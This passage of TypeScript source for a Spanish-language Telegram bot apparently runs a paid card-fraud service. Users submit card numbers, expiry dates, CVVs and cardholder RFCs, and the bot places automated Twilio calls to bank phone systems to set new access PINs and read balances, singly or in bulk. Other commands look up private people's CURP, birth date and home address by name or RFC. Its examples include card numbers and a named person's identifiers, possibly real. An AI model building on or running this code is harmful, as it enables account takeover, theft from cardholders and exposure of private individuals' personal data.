  { command: "help",        description: "Muestra la ayuda" },
  { command: "numero",      description: "Ver o cambiar el número al que llama el bot" },
  { command: "salida",      description: "Ver o configurar los números de salida de Twilio" },
  { command: "usuarios",    description: "Lista de usuarios autorizados" },
  { command: "admins",      description: "Lista los administradores del bot" },
  { command: "admin",       description: "Agrega o quita administradores" },
  { command: "add",         description: "Autoriza a un usuario de Telegram" },
  { command: "eliminar",    description: "Elimina a un usuario autorizado" },
  { command: "creditos",    description: "Agregar o quitar créditos a un usuario" },
  { command: "fijos",       description: "Ver o configurar valores fijos del bot" },
] as const;

function getAdminCommands() {
  // /reporte y su alias heredado /exportar son comandos secretos: funcionan
  // únicamente para el administrador inicial, pero nunca se publican en el menú.
  return [...ADMIN_COMMANDS];
}

function adminCommandHelp(): string {
  return [
    "🛡️ *ADMINISTRACIÓN*",
    "",
    "Comandos disponibles:",
    ...getAdminCommands().map(({ command, description }) => `/${command} — ${description}`),
  ].join("\n");
}

async function inheritPublicCommandMenu(userId: string): Promise<void> {
  await bot.telegram.deleteMyCommands({
    scope: { type: "chat", chat_id: Number(userId) },
  });
}

bot.start(async (ctx) => {
  const userId = ctx.from?.id;
  const authorized = userId ? await isAuthorized(String(userId)) : false;

  if (authorized) {
    if (ctx.from?.username) {
      void updateUserUsername(String(userId), ctx.from.username);
    }
    await ctx.reply(
      WELCOME_MESSAGE + "\n\n🤖 ¿Qué necesitás hacer?",
      { parse_mode: "Markdown", ...menuKeyboard(userId) },
    );
  } else {
    await ctx.reply(
      WELCOME_MESSAGE + `\n\n🚫 *No estás autorizado.*\n\nPara acceder pedile a un admin que te agregue con tu ID: \`${userId}\``,
      { parse_mode: "Markdown" },
    );
  }
});

bot.command("menu", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.reply(
    "🌈✨ *MENÚ PRINCIPAL* ✨🌈\n\n" +
    "🔵 Elige la operación que quieres realizar 👇",
    { parse_mode: "Markdown", ...menuKeyboard(ctx.from?.id) },
  );
});

bot.help(async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.reply(HELP, { parse_mode: "Markdown", ...menuKeyboard(ctx.from?.id) });
});

bot.command("ayuda", async (ctx) => {
  const userId = ctx.from?.id;
  const authorized = userId ? await isAuthorized(String(userId)) : false;

  if (authorized) {
    if (ctx.from?.username) {
      void updateUserUsername(String(userId), ctx.from.username);
    }
    await ctx.reply(
      WELCOME_MESSAGE + "\n\n" + HELP,
      { parse_mode: "Markdown", ...menuKeyboard(userId) },
    );
  } else {
    await ctx.reply(
      WELCOME_MESSAGE + `\n\n🚫 *No estás autorizado.*\n\nPara acceder pedile a un admin que te agregue con tu ID: \`${userId}\``,
      { parse_mode: "Markdown" },
    );
  }
});

// /cargar — información para cargar créditos vía @SALDOSB
bot.command("cargar", async (ctx) => {
  const userId = ctx.from?.id;
  await ctx.reply(
    `💳 *Cargar créditos*\n\n` +
    `Para agregar créditos a tu cuenta contáctate con @SALDOSB 📩\n\n` +
    `Dile tu ID de usuario:\n\`${userId}\`\n\n` +
    `Una vez cargados podrás usar:\n` +
    `• /saldo — genera clave + consulta saldo ✨\n` +
    `• /ss — consulta saldo directo 💰\n` +
    `• /masaldo y /mass — para varias tarjetas ⚡`,
    { parse_mode: "Markdown" },
  );
});

bot.command("datos", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const query = parseDatosQuery(getArgs(ctx).join(" "));
  if (!query) {
    datosWizards.add(chatId);
    await ctx.reply(
      "🔎 Búsqueda de datos\n\n" +
      "Envía cualquier texto que contenga el nombre completo y un RFC10 o RFC completo.\n" +
      "Pueden venir en cualquier orden o formato.\n\n" +
      "Ejemplo:\nNombre: MARÍA LÓPEZ PÉREZ\nRFC: LOPM900101ABC\n\n" +
      "/cancelar para salir",
    );
    return;
  }

  await ctx.reply("🔍 Buscando coincidencia exacta…");
  const person = await lookupIonosPerson(query.fullName, query.rfcPrefix);
  await ctx.reply(
    person
      ? formatDatosResult(query.fullName, person)
      : "❌ No se encontró una coincidencia única con ese nombre completo y RFC.",
  );
});

async function sendCurpNameLookup(
  chatId: string,
  fullNames: string[],
): Promise<void> {
  const results = await lookupIonosPeopleByNames(fullNames);
  await bot.telegram.sendMessage(chatId, formatCurpNameResults(results));
}

bot.command("curp", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const input = getArgs(ctx).join(" ");
  const prefixes = parseCurpPrefixes(input);
  const nameQueries = prefixes ? null : parseCurpNameQueries(input);
  if (!prefixes && !nameQueries) {
    curpWizards.add(chatId);
    await ctx.reply(
      "🪪 Consulta de CURP\n\n" +
      "Envía uno o varios nombres completos, uno por línea.\n" +
      "Por cada nombre se obtiene el primer CURP encontrado.\n" +
      "También puedes enviar uno o varios RFC10 o RFC completos.\n\n" +
      "Ejemplo por nombre:\nMARÍA LÓPEZ PÉREZ\n\n" +
      "Ejemplo por RFC:\nLOPM900101 JEBC520503PZ4\n\n" +
      `Máximo ${MAX_CURP_BATCH} RFC por consulta.\n/cancelar para salir`,
    );
    return;
  }
  if (nameQueries) {
    const names = nameQueries.map((query) => query.fullName);
    await ctx.reply(
      `🔍 Buscando CURP para ${names.length} nombre${names.length === 1 ? "" : "s"}…\n` +
      "La base es grande; te enviaré el resultado cuando termine.",
    );
    void sendCurpNameLookup(chatId, names).catch((error) => {
      logger.error({ err: error }, "failed to send CURP name lookup result");
    });
    return;
  }
  if (!prefixes) return;
  await ctx.reply(`🔍 Buscando ${prefixes.length} RFC…`);
  await ctx.reply(formatCurpResults(await lookupIonosCurps(prefixes)));
});

// --- Botones del menú principal ---
bot.action(/^cancel_call:(CA[a-fA-F0-9]{32})$/, async (ctx) => {
  const userId = ctx.from?.id;
  const callSid = ctx.match[1];
  if (!userId || !callSid) {
    await ctx.answerCbQuery("No se pudo identificar la llamada.");
    return;
  }
  await ctx.answerCbQuery("Cancelando llamada…");
  if (!(await isAuthorized(String(userId)))) return;

  const result = await cancelOwnedCall(callSid, String(userId));
  if (result.outcome === "not_found") {
    await ctx.reply("🚫 No puedes cancelar esta llamada.");
    return;
  }
  if (result.outcome === "already_finished") {
    stopCallProgress(callSid);
    await ctx.editMessageReplyMarkup(undefined).catch(() => {});
    await ctx.reply("ℹ️ La llamada ya había terminado.");
    return;
  }

  stopCallProgress(callSid);
  const claveState = result.log.callType === "clave"
    ? result.log.questionState as ClaveState | null
    : null;
  if (claveState?.pendingSaldo) {
    await refundSaldoCreditOnce(result.log.id, result.log.telegramUserId, SALDO_COST)
      .catch((err) => logger.warn({ err }, "no se pudo devolver saldo de llamada cancelada"));
  }
  notifyMasaldoComboEnd(result.log.chatId, false, callSid);
  notifyMassCallEnd(
    result.log.chatId,
    callSid,
    false,
    "cancelada por el usuario",
  );
  await ctx
    .editMessageText(`🛑 Llamada cancelada · ****${result.log.cardLast4 ?? "----"}`)
    .catch(() => {});
});

bot.action(/^more_data:(\d+)$/, async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  const userId = String(ctx.from?.id ?? "");
  const callLogId = Number(ctx.match[1]);
  const [log] = await db
    .select({ questionState: callLogsTable.questionState })
    .from(callLogsTable)
    .where(
      and(
        eq(callLogsTable.id, callLogId),
        eq(callLogsTable.telegramUserId, userId),
      ),
    )
    .limit(1);

  if (!log) {
    await ctx.answerCbQuery("Esta consulta no está disponible.", { show_alert: true });
    return;
  }

  const state = log.questionState as Record<string, unknown> | null;
  const snapshot = state?.["reportSnapshot"];
  const reportSnapshot = snapshot && typeof snapshot === "object"
    ? snapshot as Record<string, unknown>
    : undefined;
  const encryptedName =
    typeof state?.["cardholderNameForAdmin"] === "string"
      ? state["cardholderNameForAdmin"]
      : typeof reportSnapshot?.["name"] === "string"
        ? reportSnapshot["name"]
        : undefined;
  const encryptedRfc =
    typeof state?.["rfcForAdmin"] === "string"
      ? state["rfcForAdmin"]
      : typeof reportSnapshot?.["rfc"] === "string"
        ? reportSnapshot["rfc"]
        : undefined;
  const fullName = decryptField(encryptedName);
  const rfc = decryptField(encryptedRfc);

  await ctx.answerCbQuery("🔍 Buscando datos…");
  await ctx.deleteMessage().catch(() => {});

  // El RFC es la llave de búsqueda; el nombre solo se usa si vino en el bloque.
  if (!rfc) {
    await ctx.reply(
      "⚠️ Esta consulta no tiene RFC asociado. Para buscar más datos, " +
      "inclúyelo junto con la tarjeta.",
    );
    return;
  }

  if (!fullName) {
    // Sin nombre: buscar por el RFC (la base devuelve el CURP y sus datos).
    await ctx.reply(formatCurpResults(await lookupIonosCurps([rfc.slice(0, 10)])));
    return;
  }

  const person = await lookupIonosPerson(fullName, rfc);
  await ctx.reply(
    person
      ? formatDatosResult(fullName, person)
      : "❌ No se encontró una coincidencia única con ese nombre completo y RFC.",
  );
});

bot.action(/^no_more_data:(\d+)$/, async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.answerCbQuery("Entendido");
  await ctx.deleteMessage().catch(() => {});
});

bot.action("saldo_btn", async (ctx) => {
  await ctx.answerCbQuery();
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  claveWizards.set(chatId, { step: "paste", pendingSaldo: true });
  await ctx.reply(
    "🔐💰 *CLAVE + SALDO*\n\n" +
    "✨ *¿Qué hace?* Primero genera una clave nueva para la tarjeta y, cuando queda lista, consulta su saldo automáticamente. ¡Dos misiones en una! 🚀\n\n" +
    "💡 *Úsalo cuando:* la tarjeta todavía no tiene clave o es la primera vez que la consultas.\n\n" +
    "📥 *¿Qué necesito?* Pégame los datos de tu tarjeta 👇\n" +
    "📋 Formato: `tarjeta/mm/aa/CVV RFC [CP]`\n\n" +
    "Ej: `5264246815085179/08/27/231 REGL551229U13 78635`\n\n" +
    "/cancelar para salir ❌",
    { parse_mode: "Markdown" },
  );
});

bot.action("ss_btn", async (ctx) => {
  await ctx.answerCbQuery();
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  ssSaldoWizards.set(chatId, { step: "awaiting_card" });
  await ctx.reply(
    "💳💵 *CONSULTAR SALDO*\n\n" +
    "✨ *¿Qué hace?* Llama al banco, entra con tu clave guardada y te trae el saldo de una tarjeta. Rápido y directo ⚡\n\n" +
    "💡 *Úsalo cuando:* la tarjeta ya tiene una clave telefónica funcionando.\n\n" +
    "📥 *¿Qué necesito?* Mándame el número de tu tarjeta 👇\n" +
    "`4189140059559905`\n\n" +
    "/cancelar para salir ❌",
    { parse_mode: "Markdown" },
  );
});

bot.action("masaldo_btn", async (ctx) => {
  await ctx.answerCbQuery("✨ Abriendo clave + saldo masivo…");
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const userId = String(ctx.from?.id);

  if (!isAdmin(ctx.from?.id)) {
    // El NIP es fijo: solo hay que verificar que exista una clave.
    const [fixedNewClave, userClaveEnc] = await Promise.all([
      getFixedNewClave(),
      getUserDefaultClave(userId),
    ]);
    const effectiveClave = userClaveEnc
      ? (decryptField(userClaveEnc) ?? fixedNewClave)
      : fixedNewClave;
    if (!effectiveClave) {
      await ctx.reply(
        "⚠️ No hay clave configurada para lanzar los combos.\n\n" +
        "Configurá tu clave con `/miclave XXXXXX`, o pedile al admin que use `/fijos clave XXXXXX`.",
        { parse_mode: "Markdown" },
      );
      return;
    }
  }

  claveWizards.delete(chatId);
  massSaldoWizards.delete(chatId);
  masaldoWizards.set(chatId, { step: "awaiting_cards" });
  await ctx.reply(
    "📦✨ *CLAVE + SALDO MASIVO* ✨📦\n\n" +
    "✨ *¿Qué hace?* Genera la clave y después consulta el saldo de varias tarjetas. ¡Una fábrica de consultas! 🏭💳\n\n" +
    "💡 *Úsalo cuando:* tienes varias tarjetas nuevas o sin clave.\n\n" +
    "📥 *¿Qué necesito?* Pégame las tarjetas, una por línea 👇\n" +
    "📋 `tarjeta/mm/aa/CVV RFC [CP]`\n\n" +
    "```\n" +
    "5264246815085179/08/27/231 REGL551229U13 78635\n" +
    "4189140059559905|03|26|819 GARJ800101H12\n" +
    "```\n\n" +
    "❌ /cancelar para salir",
    { parse_mode: "Markdown" },
  );
});

bot.action("mass_btn", async (ctx) => {
  await ctx.answerCbQuery("🔥 Abriendo consulta masiva…");
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const userId = String(ctx.from?.id);

  const [userClaveEnc, dbGlobalClave] = await Promise.all([
    getUserDefaultClave(userId),
    getIvrAccessCode(),
  ]);
  const effectiveClave =
    (userClaveEnc ? decryptField(userClaveEnc) : null)
    ?? dbGlobalClave
    ?? config.ivrAccessCode;
  if (!effectiveClave) {
    await ctx.reply(
      "⚠️ No tenés clave configurada. Usá `/miclave XXXXXX` o `/saldo` para generarla.",
      { parse_mode: "Markdown" },
    );
    return;
  }

  claveWizards.delete(chatId);
  masaldoWizards.delete(chatId);
  massSaldoWizards.set(chatId, { step: "awaiting_cards" });
  await ctx.reply(
    "🔥📊 *CONSULTA MASIVA DE SALDO* 📊🔥\n\n" +
    "✨ *¿Qué hace?* Consulta en paralelo el saldo de varias tarjetas que ya tienen clave. ¡Todas a trabajar al mismo tiempo! ⚡\n\n" +
    "💡 *Úsalo cuando:* las tarjetas ya tienen su clave telefónica asignada.\n\n" +
    (!userClaveEnc ? "💡 Usando la clave global.\n\n" : "") +
    "📥 *¿Qué necesito?* Pégame las tarjetas, una por línea 👇\n\n" +
    "```\n" +
    "4189140059559905|04|27|123|NOMBRE COMPLETO\n" +
    "5264246815085179|09|28|456\n" +
    "4111111111111111\n" +
    "```\n\n" +
    "❌ /cancelar para salir",
    { parse_mode: "Markdown" },
  );
});

bot.action("datos_btn", async (ctx) => {
  await ctx.answerCbQuery("🔎 Abriendo búsqueda de datos…");
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  datosWizards.add(chatId);
  curpWizards.delete(chatId);
  await ctx.reply(
    "🔎🌈 *CONSULTAR DATOS* 🌈🔎\n\n" +
    "✨ *¿Qué hace?* Busca una coincidencia exacta y única para mostrar CURP, nacimiento, edad, domicilio y código postal disponibles. ¡Modo detective activado! 🕵️\n\n" +
    "💡 *Úsalo cuando:* conoces el nombre completo y el RFC de la persona.\n\n" +
    "📥 *¿Qué necesito?* Envía el nombre completo y los primeros 10 caracteres del RFC.\n\n" +
    "Ejemplo:\n`MARÍA LÓPEZ PÉREZ LOPM900101`\n\n" +
    "❌ /cancelar para salir",
    { parse_mode: "Markdown" },
  );
});

bot.action("curp_btn", async (ctx) => {
  await ctx.answerCbQuery("🪪 Abriendo consulta de CURPs…");
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  curpWizards.add(chatId);
  datosWizards.delete(chatId);
  await ctx.reply(
    "🪪✨ *CONSULTAR CURPs* ✨🪪\n\n" +
    "✨ *¿Qué hace?* Busca un CURP usando el nombre completo. Si hay varios nombres iguales, entrega el primer resultado. También convierte varios RFC en sus CURP.\n\n" +
    "📥 *Por nombre:* Envía uno o varios nombres completos, uno por línea.\n" +
    "Ejemplo:\n`MARÍA LÓPEZ PÉREZ\nJUAN CARLOS GARCÍA RUIZ`\n\n" +
    "📥 *Por RFC:* Envía hasta 50 RFC10 o RFC completos.\n" +
    "Ejemplo: `LOPM900101 JEBC520503PZ4`\n\n" +
    "❌ /cancelar para salir",
    { parse_mode: "Markdown" },
  );
});

bot.action("creditos_btn", async (ctx) => {
  await ctx.answerCbQuery("🪙 Abriendo centro de créditos…");
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.reply(
    "🪙💎 *CENTRO DE CRÉDITOS* 💎🪙\n\n" +
    "✨ Revisa tu saldo de créditos o elige un paquete para recargar.\n\n" +
    "¿Qué quieres hacer? 👇",
    {
      parse_mode: "Markdown",
      ...Markup.inlineKeyboard([
        [styledCallback("👀 Ver mis créditos", "view_credits_btn", "primary")],
        [styledCallback("⚡ Auto recargar créditos", "recharge_credits_btn", "success")],
        [styledCallback("⬅️ Volver al menú", "main_menu_btn", "primary")],
      ]),
    },
  );
});

bot.action("view_credits_btn", async (ctx) => {
  await ctx.answerCbQuery("👀 Consultando tus créditos…");
  if (!(await ensureAuthorized(ctx))) return;
  const userId = String(ctx.from?.id);
  const credits = await getUserCredits(userId);
  const rounded = Math.round(credits * 100) / 100;
  await ctx.reply(
    `🪙 *TUS CRÉDITOS DISPONIBLES*\n\n` +
    `💎 Saldo actual: *${rounded.toFixed(2)} créditos*\n\n` +
    `Costo por operación:\n` +
    `• 💳 Consulta de saldo: *${SALDO_COST}* crédito\n` +
    `• 🔐 Generación de clave: *${CLAVE_COST}* crédito\n\n` +
    `¿Necesitas más? Pulsa *Auto recargar créditos* ⚡`,
    {
      parse_mode: "Markdown",
      ...Markup.inlineKeyboard([
        [styledCallback("⚡ Auto recargar créditos", "recharge_credits_btn", "success")],
        [styledCallback("⬅️ Volver al menú", "main_menu_btn", "primary")],
      ]),
    },
  );
});

bot.action("recharge_credits_btn", async (ctx) => {
  await ctx.answerCbQuery("⚡ Elige tu paquete…");
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.reply(
    "⚡💎 *AUTO RECARGAR CRÉDITOS* 💎⚡\n\n" +
    "Elige cuántos créditos quieres solicitar 👇\n\n" +
    "💡 El paquete mínimo es de *20 créditos por $1,000 MXN*.\n" +
    "Después del depósito, envía tu comprobante a @saldosb para validarlo.",
    {
      parse_mode: "Markdown",
      ...Markup.inlineKeyboard([
        [
          styledCallback("20 créditos · $1,000", "recharge_pkg:20", "success"),
          styledCallback("40 créditos · $2,000", "recharge_pkg:40", "success"),
        ],
        [
          styledCallback("60 créditos · $3,000", "recharge_pkg:60", "success"),
          styledCallback("100 créditos · $5,000", "recharge_pkg:100", "success"),
        ],
        [styledCallback("⬅️ Volver a créditos", "creditos_btn", "primary")],
      ]),
    },
  );
});

bot.action(/^recharge_pkg:(20|40|60|100)$/, async (ctx) => {
  await ctx.answerCbQuery("📋 Preparando datos de depósito…");
  if (!(await ensureAuthorized(ctx))) return;
  const credits = Number(ctx.match[1]);
  const price = credits * 50;
  const account = process.env["CREDIT_DEPOSIT_ACCOUNT"]?.trim();
  const institution = process.env["CREDIT_DEPOSIT_INSTITUTION"]?.trim();
  const holder = process.env["CREDIT_DEPOSIT_HOLDER"]?.trim();
  if (!account || !institution || !holder) {
    await ctx.reply(
      "⚠️ Los datos de depósito todavía no están configurados. Contacta a @saldosb para solicitar tu recarga.",
      Markup.inlineKeyboard([
        [styledUrl("📩 Contactar a @saldosb", "https://t.me/saldosb", "primary")],
      ]),
    );
    return;
  }

  await ctx.reply(
    "✅ *PAQUETE SELECCIONADO*\n\n" +
    `🪙 Créditos: *${credits}*\n` +
    `💵 Total a depositar: *$${price.toLocaleString("es-MX")} MXN*\n\n` +
    "🏦 *Datos para el depósito*\n" +
    `• Institución: ${institution.replace(/[*_`\[\]]/g, "")}\n` +
    `• Cuenta/CLABE: \`${account.replace(/\D/g, "")}\`\n` +
    `• Titular: ${holder.replace(/[*_`\[\]]/g, "")}\n\n` +
    "📸 Cuando termines, envía el comprobante a @saldosb junto con:\n" +
    `• Tu ID: \`${ctx.from?.id}\`\n` +
    `• Paquete: *${credits} créditos*\n\n` +
    "⏳ Los créditos se agregan después de validar el depósito.",
    {
      parse_mode: "Markdown",
      ...Markup.inlineKeyboard([
        [styledUrl("📩 Enviar comprobante a @saldosb", "https://t.me/saldosb", "success")],
        [styledCallback("⬅️ Elegir otro paquete", "recharge_credits_btn", "primary")],
      ]),
    },
  );
});

bot.action("main_menu_btn", async (ctx) => {
  await ctx.answerCbQuery("🌈 Volviendo al menú…");
  if (!(await ensureAuthorized(ctx))) return;
  await ctx.reply(
    "🌈✨ *MENÚ PRINCIPAL* ✨🌈\n\n" +
    "🔵 Elige la operación que quieres realizar 👇",
    { parse_mode: "Markdown", ...menuKeyboard(ctx.from?.id) },
  );
});

bot.action("admin_menu_btn", async (ctx) => {
  await ctx.answerCbQuery("🛡️ Abriendo administración…");
  if (!(await ensureAdmin(ctx))) return;
  await ctx.reply(adminCommandHelp(), {
    parse_mode: "Markdown",
    ...Markup.inlineKeyboard([
      [styledCallback("⬅️ Volver al menú", "main_menu_btn", "primary")],
    ]),
  });
});

bot.action("clave_btn", async (ctx) => {
  await ctx.answerCbQuery();
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  claveWizards.set(chatId, { step: "paste" });
  await ctx.reply(
    "🔐 *Vamos a programar tu clave de acceso*\n\n" +
    "📋 *Paso 1:* Pegá el bloque con los datos de tu tarjeta.\n\n" +
    "El bloque tiene que incluir RFC/CURP, edad y código postal. " +
    "Si además incluís la línea con número|mes|año|CVV, " +
    "me salto el siguiente paso y vamos directo a la clave nueva 🚀\n\n" +
    "Ejemplo de bloque:\n" +
    "```\n" +
    "🔎 Información encontrada\n" +
    "💳 card : 5264246815085179\n" +
    "👤 Nombre : LEONOR REYNA GUEVARA\n" +
    "🪪 curp/rfc : REGL551229U13\n" +
    "🎂 años : 70 años\n" +
    "📮 postal : Cp 78635\n" +
    "```\n\n" +
    "Mandá /cancelar en cualquier momento para salir. ❌",
    { parse_mode: "Markdown" },
  );
});

bot.command("numero", async (ctx) => {
  if (!(await ensureAdmin(ctx))) return;
  const [line] = getArgs(ctx);
  if (!line) {
    const current = await getIvrLine();
    await ctx.reply(
      current
        ? `📞 Número configurado: \`${current}\``
        : "⚠️ No hay número configurado. Usá `/numero +525512345678`.",
      { parse_mode: "Markdown" },
    );
    return;
  }
  if (!/^\+?[0-9]{6,15}$/.test(line)) {
    await ctx.reply("Formato inválido. Ej: `/numero +525512345678`", { parse_mode: "Markdown" });
    return;
  }
  await setIvrLine(line);
  await ctx.reply(`✅ Número configurado: \`${line}\``, { parse_mode: "Markdown" });
});

const SALDO_COST = 0.10;
const CLAVE_COST = 1;

// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
// /ss — saldo rápido: consulta directa con la clave ya configurada
// Igual que /consulta pero con nombre corto y accesible para todos.
// ---------------------------------------------------------------------------
bot.command("ss", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const parsedInline = parseSaldoLine(getArgs(ctx).join(" "));
  if (!parsedInline) {
    // Sin args o tarjeta inválida → wizard interactivo
    ssSaldoWizards.set(chatId, { step: "awaiting_card" });
    await ctx.reply(
      "💰 *Consulta de saldo*\n\n" +
      "Mándame la tarjeta sola o con sus datos completos 👇\n" +
      "`4189140059559905`\n" +
      "`4189140059559905|04|27|123|NOMBRE COMPLETO`\n\n" +
      "_Tu tarjeta ya debe tener clave asignada. Si no, usá /saldo_ ✨\n\n" +
      "/cancelar para salir ❌",
      { parse_mode: "Markdown" },
    );
    return;
  }
  const card = parsedInline.card;
  const userId = String(ctx.from?.id);

  // Pre-flight: verificar que haya una clave configurada (personal → DB global → env)
  const [ssUserClaveEnc, ssDbGlobalClave] = await Promise.all([
    getUserDefaultClave(userId),
    getIvrAccessCode(),
  ]);
  const ssEffectiveClave =
    (ssUserClaveEnc ? decryptField(ssUserClaveEnc) : null)
    ?? ssDbGlobalClave
    ?? config.ivrAccessCode;
  if (!ssEffectiveClave) {
    await ctx.reply(
      "⚠️ No tenés clave configurada. Usá `/miclave XXXXXX` o `/saldo` para generarla.",
      { parse_mode: "Markdown" },
    );
    return;
  }
  if (!ssUserClaveEnc) {
    await ctx.reply("💡 Usando la clave global configurada.");
  }

  if (!isAdmin(ctx.from?.id)) {
    const charged = await deductUserCredits(userId, SALDO_COST);
    if (!charged) {
      await ctx.reply(
        `❌ Sin créditos suficientes. Necesitás al menos *${SALDO_COST}* créditos.\n\nPedile a un admin que te cargue con \`/creditos ${userId} 1\`.`,
        { parse_mode: "Markdown" },
      );
      return;
    }
  }
  try {
    const fromNumbers = await getFromNumbers();
    const sid = await initiateCall({
      telegramUserId: userId,
      chatId,
      extension: card,
      includeToken: true,
      callType: "saldo",
      fromNumber: fromNumbers[0],
      cardExpiry: parsedInline.expiry?.replace("/", ""),
      cardCvv: parsedInline.cvv,
      initialQuestionState: {
        saldoResultFormat: "detailed",
        rfcForAdmin: parsedInline.rfc ? encryptField(parsedInline.rfc) : undefined,
        ageForAdmin: parsedInline.age ? encryptField(parsedInline.age) : undefined,
        cardholderNameForAdmin: parsedInline.cardholderName
          ? encryptField(parsedInline.cardholderName)
          : undefined,
      },
    });
    logger.info({ sid, card: card.slice(-4) }, "ss saldo initiated");
    await startCallProgress(sid, chatId, "saldo", card.slice(-4));
  } catch (err) {
    await refundUserCredits(userId, SALDO_COST);
    if (err instanceof NoLineConfiguredError) {
      await ctx.reply("⚠️ No hay número configurado. Usá `/numero +525512345678`.", { parse_mode: "Markdown" });
      return;
    }
    logger.error({ err }, "failed to initiate ss saldo call");
    const reason = describeTwilioError(err);
    await ctx.reply(
      `❌ No se pudo iniciar la llamada.${reason ? `\n\n*Motivo:* ${reason}` : ""}`,
      { parse_mode: "Markdown" },
    );
  }
});

// ---------------------------------------------------------------------------
// /mass — consulta masiva de saldo: una tarjeta por línea (wizard)
// ---------------------------------------------------------------------------
bot.command("mass", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const massUserId = String(ctx.from?.id);

  // Pre-flight: verificar que haya una clave configurada (personal → DB global → env)
  const [massUserClaveEnc, massDbGlobalClave] = await Promise.all([
    getUserDefaultClave(massUserId),
    getIvrAccessCode(),
  ]);
  const massEffectiveClave =
    (massUserClaveEnc ? decryptField(massUserClaveEnc) : null)
    ?? massDbGlobalClave
    ?? config.ivrAccessCode;
  if (!massEffectiveClave) {
    await ctx.reply(
      "⚠️ No tenés clave configurada. Usá `/miclave XXXXXX` o `/saldo` para generarla.",
      { parse_mode: "Markdown" },
    );
    return;
  }

  claveWizards.delete(chatId);
  masaldoWizards.delete(chatId);
  massSaldoWizards.set(chatId, { step: "awaiting_cards" });

  const massUsingGlobal = !massUserClaveEnc;
  await ctx.reply(
    "🔥 *Consulta masiva de saldo*\n\n" +
    (massUsingGlobal ? "💡 Usando la clave global.\n\n" : "") +
    "Pégame las tarjetas a consultar, *una por línea*.\n" +
    "Podés agregar vencimiento, CVV y nombre para recibir el resultado completo 👇\n\n" +
    "```\n" +
    "4189140059559905|04|27|123|NOMBRE COMPLETO\n" +
    "5264246815085179|09|28|456\n" +
    "4111111111111111\n" +
    "```\n\n" +
    "/cancelar para salir ❌",
    { parse_mode: "Markdown" },
  );
});

// ---------------------------------------------------------------------------
// /masaldo — combo masivo: genera clave y consulta saldo para varias tarjetas
// Una línea por tarjeta: tarjeta/mm/aa/CVV RFC [CP]
// ---------------------------------------------------------------------------
bot.command("masaldo", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const userId = String(ctx.from?.id);

  // Pre-flight: verificar la clave antes de abrir el wizard (el NIP es fijo).
  if (!isAdmin(ctx.from?.id)) {
    const [fixedNewClave, userClaveEnc] = await Promise.all([
      getFixedNewClave(),
      getUserDefaultClave(userId),
    ]);
    const effectiveClave = userClaveEnc ? (decryptField(userClaveEnc) ?? fixedNewClave) : fixedNewClave;
    if (!effectiveClave) {
      await ctx.reply(
        "⚠️ No hay clave configurada para lanzar los combos.\n\n" +
        "Configurá tu clave con `/miclave XXXXXX`, o pedile al admin que use `/fijos clave XXXXXX`.",
        { parse_mode: "Markdown" },
      );
      return;
    }
  }

  claveWizards.delete(chatId);
  masaldoWizards.set(chatId, { step: "awaiting_cards" });
  await ctx.reply(
    "📦 *Clave + saldo masivo*\n\n" +
    "Pégame las tarjetas, una por línea 👇\n" +
    "📋 Formato: `tarjeta/mm/aa/CVV RFC [CP]`\n\n" +
    "```\n" +
    "5264246815085179/08/27/231 REGL551229U13 78635\n" +
    "4189140059559905|03|26|819 GARJ800101H12\n" +
    "```\n\n" +
    "• Separador `/` o `|` · año 2 o 4 dígitos\n" +
    "• RFC requerido · CP opcional (sin CP uso `86250`)\n\n" +
    "/cancelar para salir ❌",
    { parse_mode: "Markdown" },
  );
});

// ---------------------------------------------------------------------------
// /saldo — flujo combinado: genera la clave y luego consulta el saldo
// Acepta inline: /saldo tarjeta/mm/aa/CVV RFC [CP]
// ---------------------------------------------------------------------------
bot.command("saldo", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!(await ensurePrivateConsultation(ctx))) return;
  const chatId = String(ctx.from?.id);
  const userId = String(ctx.from?.id);

  // Formato inline: /saldo tarjeta/mm/aa/CVV RFC [CP] → lanzar sin wizard
  const rawArgs = getArgs(ctx);
  if (rawArgs.length > 0) {
    const inlineText = rawArgs.join(" ");
    const parsed = parseMasaldoLine(inlineText);
    if (parsed) {
      const [configuredNip, fixedNewClave, userClaveEnc] = await Promise.all([
        getFixedNip(),
        getFixedNewClave(),
        getUserDefaultClave(userId),
      ]);
      const newClave = userClaveEnc ? (decryptField(userClaveEnc) ?? fixedNewClave) : fixedNewClave;
      // El NIP es fijo: la configuración solo puede sobreescribirlo.
      const fixedNip = configuredNip || FIXED_CLAVE_NIP;
